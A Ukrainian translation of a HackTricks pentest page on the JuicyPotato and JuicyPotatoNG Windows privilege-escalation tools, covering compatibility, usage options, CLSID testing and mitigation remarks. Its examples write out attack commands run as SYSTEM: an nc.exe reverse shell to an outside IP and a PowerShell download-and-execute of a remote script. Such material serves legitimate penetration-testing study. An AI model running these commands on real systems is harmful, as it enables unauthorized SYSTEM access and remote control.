# JuicyPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING] > JuicyPotato є застарілим. Зазвичай він працює у Windows до версії Windows 10 1803 / Windows Server 2016 включно. Зміни Microsoft, починаючи з Windows 10 1809 / Server 2019, порушили роботу оригінального методу. Для цих і новіших збірок розгляньте сучасні альтернативи, як-от PrintSpoofer, RoguePotato, SharpEfsPotato/EfsPotato, GodPotato та інші. Актуальні варіанти та інструкції з використання дивіться на сторінці нижче.

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## Juicy Potato (зловживання золотими привілеями) <a href="#juicy-potato-abusing-the-golden-privileges" id="juicy-potato-abusing-the-golden-privileges"></a>

_Підсолоджена версія_ [_RottenPotatoNG_](https://github.com/breenmachine/RottenPotatoNG)_, із краплею соку, тобто **ще один інструмент підвищення локальних привілеїв — від облікових записів служб Windows до NT AUTHORITY\SYSTEM**_<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="you-can-download-juicypotato-from-httpsciappveyorcomprojectohpejuicy-potatobuildartifacts"></span>Завантажити juicypotato можна з [https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts](https://ci.appveyor.com/project/ohpe/juicy-potato/build/artifacts)

### <span class="translation-source-anchor" id="compatibility-quick-notes"></span>Коротко про сумісність

- Надійно працює у Windows 10 1803 і Windows Server 2016 та старіших версіях, якщо в поточному контексті є SeImpersonatePrivilege або SeAssignPrimaryTokenPrivilege.
- У Windows 10 1809 / Windows Server 2019 та новіших версіях роботу порушено через посилення захисту Microsoft. Для цих збірок скористайтеся альтернативами, посилання на які наведено вище.

### Підсумок <a href="#summary" id="summary"></a>

[**З файлу Readme Juicy Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md)**:**<sup>[[1]](#references)</sup>

[RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) та його [варіанти](https://github.com/decoder-it/lonelypotato) використовують ланцюжок підвищення привілеїв, заснований на [`BITS`](<https://msdn.microsoft.com/en-us/library/windows/desktop/bb968799(v=vs.85).aspx>) [службі](https://github.com/breenmachine/RottenPotatoNG/blob/4eefb0dd89decb9763f2bf52c7a067440a9ec1f0/RottenPotatoEXE/MSFRottenPotato/MSFRottenPotato.cpp#L126) з прослуховувачем MiTM на `127.0.0.1:6666` і за наявності привілеїв `SeImpersonate` або `SeAssignPrimaryToken`. Під час аналізу збірки Windows ми виявили конфігурацію, у якій `BITS` було навмисно вимкнено, а порт `6666` уже використовувався.

Ми вирішили перетворити [RottenPotatoNG](https://github.com/breenmachine/RottenPotatoNG) на зброю: **Зустрічайте Juicy Potato**.

> Щоб ознайомитися з теорією, дивіться [Rotten Potato — підвищення привілеїв від облікових записів служб до SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/) і переходьте за ланцюжком посилань та джерел.<sup>[[4]](#references)</sup>

Окрім `BITS`, можна зловживати кількома COM-серверами. Вони мають лише:

1. допускати створення екземпляра поточним користувачем, зазвичай «користувачем служби» з привілеями імперсонації
2. реалізовувати інтерфейс `IMarshal`
3. працювати від імені користувача з підвищеними привілеями (SYSTEM, Administrator, …)

Після кількох тестів ми отримали й перевірили великий список [цікавих CLSID](http://ohpe.it/juicy-potato/CLSID/) у кількох версіях Windows.

### Соковиті подробиці <a href="#juicy-details" id="juicy-details"></a>

JuicyPotato дає змогу:<sup>[[1]](#references)</sup>

- **Цільовий CLSID** _виберіть будь-який потрібний CLSID._ [_Тут_](http://ohpe.it/juicy-potato/CLSID/) _можна знайти список, упорядкований за версіями ОС._
- **Порт прослуховування COM** _задайте бажаний порт прослуховування COM (замість зашитого в коді значення 6666, яке передається під час маршалінгу)_
- **IP-адреса прослуховування COM** _прив’яжіть сервер до будь-якої IP-адреси_
- **Режим створення процесу** _залежно від привілеїв користувача, від імені якого виконується імперсонація, можна вибрати один із варіантів:_
  - `CreateProcessWithToken` (потрібен `SeImpersonate`)
  - `CreateProcessAsUser` (потрібен `SeAssignPrimaryToken`)
  - `both`
- **Процес для запуску** _запустіть виконуваний файл або скрипт, якщо експлуатація вразливості буде успішною_
- **Аргументи процесу** _налаштуйте аргументи запущеного процесу_
- **Адреса RPC-сервера** _для прихованого підходу можна автентифікуватися на зовнішньому RPC-сервері_
- **Порт RPC-сервера** _корисно, якщо потрібно автентифікуватися на зовнішньому сервері, а брандмауер блокує порт `135`…_
- **ТЕСТОВИЙ режим** _переважно для тестування, наприклад CLSID. Він створює DCOM і виводить користувача токена. Дивіться_ [_тут — інструкції з тестування_](http://ohpe.it/juicy-potato/Test/)

### Використання <a href="#usage" id="usage"></a>

```
T:\>JuicyPotato.exe
JuicyPotato v0.1

Mandatory args:
-t createprocess call: <t> CreateProcessWithTokenW, <u> CreateProcessAsUser, <*> try both
-p <program>: program to launch
-l <port>: COM server listen port


Optional args:
-m <ip>: COM server listen address (default 127.0.0.1)
-a <argument>: command line argument to pass to program (default NULL)
-k <ip>: RPC server ip address (default 127.0.0.1)
-n <port>: RPC server listen port (default 135)
```

### Підсумкові думки <a href="#final-thoughts" id="final-thoughts"></a>

[**З файлу Readme Juicy-Potato**](https://github.com/ohpe/juicy-potato/blob/master/README.md#final-thoughts)**:**<sup>[[1]](#references)</sup>

Якщо користувач має привілей `SeImpersonate` або `SeAssignPrimaryToken`, то ви — **SYSTEM**.

Запобігти зловживанню всіма цими COM-серверами майже неможливо. Можна подумати про зміну дозволів для цих об’єктів через `DCOMCNFG`, але успіху не гарантовано — це буде непросто.

Справжнє рішення — захистити конфіденційні облікові записи й програми, що працюють від імені облікових записів `* SERVICE`. Вимкнення `DCOM` безперечно перешкодило б цій експлуатації вразливості, але могло б серйозно вплинути на роботу базової ОС.

Джерело: [http://ohpe.it/juicy-potato/](http://ohpe.it/juicy-potato/)<sup>[[3]](#references)</sup>

## JuicyPotatoNG (2022+)

JuicyPotatoNG повертає локальне підвищення привілеїв у стилі JuicyPotato на сучасних версіях Windows, поєднуючи:<sup>[[2]](#references)</sup>
- Розв’язання OXID через DCOM до локального RPC-сервера на вибраному порту, що дає змогу уникнути старого прослуховувача на жорстко заданій адресі 127.0.0.1:6666.
- Перехоплення SSPI для захоплення вхідної автентифікації SYSTEM та імперсонації від її імені без потреби у RpcImpersonateClient; це також дає змогу використовувати CreateProcessAsUser, коли наявний лише SeAssignPrimaryTokenPrivilege.
- Прийоми для задоволення обмежень активації DCOM (наприклад, колишньої вимоги щодо групи INTERACTIVE під час націлювання на класи PrintNotify / ActiveX Installer Service).

Важливі примітки (поведінка змінюється між збірками):<sup>[[2]](#references)</sup>
- Вересень 2022 року: початковий метод працював у підтримуваних версіях Windows 10/11 і Server за допомогою «прийому з INTERACTIVE».
- Оновлення від авторів за січень 2023 року: згодом Microsoft заблокувала прийом з INTERACTIVE. Інший CLSID ({A9819296-E5B3-4E67-8226-5E72CE9E1FB7}) відновлює можливість експлуатації, але, згідно з їхньою публікацією, лише у Windows 11 / Server 2022.

Базове використання (інші прапорці наведено в довідці):

```
JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c whoami"  
# Useful helpers:  
#  -b  Bruteforce all CLSIDs (testing only; spawns many processes)  
#  -s  Scan for a COM port not filtered by Windows Defender Firewall  
#  -i  Interactive console (only with CreateProcessAsUser)
```

Якщо ви націлюєтеся на Windows 10 1809 / Server 2019, де класичний JuicyPotato виправлено, віддайте перевагу альтернативам, посилання на які наведено вгорі (RoguePotato, PrintSpoofer, EfsPotato/GodPotato тощо). NG може бути доречним залежно від збірки та стану служби.

## <span class="translation-source-anchor" id="examples"></span>Приклади

Примітка: список CLSID, які можна спробувати, наведено [на цій сторінці](https://ohpe.it/juicy-potato/CLSID/).

### <span class="translation-source-anchor" id="get-a-ncexe-reverse-shell"></span>Отримання зворотної оболонки nc.exe

```
c:\Users\Public>JuicyPotato -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c c:\users\public\desktop\nc.exe -e cmd.exe 10.10.10.12 443" -t *

Testing {4991d34b-80a1-4291-83b6-3328366b9097} 1337
......
[+] authresult 0
{4991d34b-80a1-4291-83b6-3328366b9097};NT AUTHORITY\SYSTEM

[+] CreateProcessWithTokenW OK

c:\Users\Public>
```

### <span class="translation-source-anchor" id="powershell-rev"></span>Зворотна оболонка PowerShell

```
.\jp.exe -l 1337 -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p c:\windows\system32\cmd.exe -a "/c powershell -ep bypass iex (New-Object Net.WebClient).DownloadString('http://10.10.14.3:8080/ipst.ps1')" -t *
```

### <span class="translation-source-anchor" id="launch-a-new-cmd-if-you-have-rdp-access"></span>Запуск нового CMD (якщо у вас є доступ через RDP)

![Зворотна оболонка PowerShell — запуск нового CMD (якщо у вас є доступ через RDP): запуск нового CMD (якщо у вас є доступ через RDP)](<../../images/image (300).png>)

## <span class="translation-source-anchor" id="clsid-problems"></span>Проблеми з CLSID

Часто CLSID, який JuicyPotato використовує за замовчуванням, **не працює** , і експлойт завершується невдачею. Зазвичай потрібно кілька спроб, щоб знайти **робочий CLSID**. Щоб отримати список CLSID для певної операційної системи, відвідайте цю сторінку:

- [https://ohpe.it/juicy-potato/CLSID/](https://ohpe.it/juicy-potato/CLSID/)

### <span class="translation-source-anchor" id="checking-clsids"></span>**Перевірка CLSID**

Спочатку вам знадобляться деякі виконувані файли, окрім juicypotato.exe.

Завантажте [Join-Object.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/utils/Join-Object.ps1) і завантажте його у свій сеанс PS, а потім завантажте та виконайте [GetCLSID.ps1](https://github.com/ohpe/juicy-potato/blob/master/CLSID/GetCLSID.ps1). Цей скрипт створить список можливих CLSID для перевірки.

Потім завантажте [test_clsid.bat ](https://github.com/ohpe/juicy-potato/blob/master/Test/test_clsid.bat)(змініть шлях до списку CLSID і до виконуваного файлу juicypotato) та запустіть його. Він почне перевіряти кожен CLSID, і **зміна номера порту означатиме, що CLSID спрацював**.

**Перевірте** робочі CLSID **за допомогою параметра -c**

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Файл README Juicy Potato (ohpe/juicy-potato)](https://github.com/ohpe/juicy-potato/blob/master/README.md)
- [2] [Дайте JuicyPotato другий шанс: JuicyPotatoNG (decoder.it)](https://decoder.cloud/2022/09/21/giving-juicypotato-a-second-chance-juicypotatong/)
- [3] [Сторінка проєкту Juicy Potato (ohpe.it)](http://ohpe.it/juicy-potato/)
- [4] [Rotten Potato — підвищення привілеїв від облікових записів служб до SYSTEM](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)

{{#include ../../banners/hacktricks-training.md}}
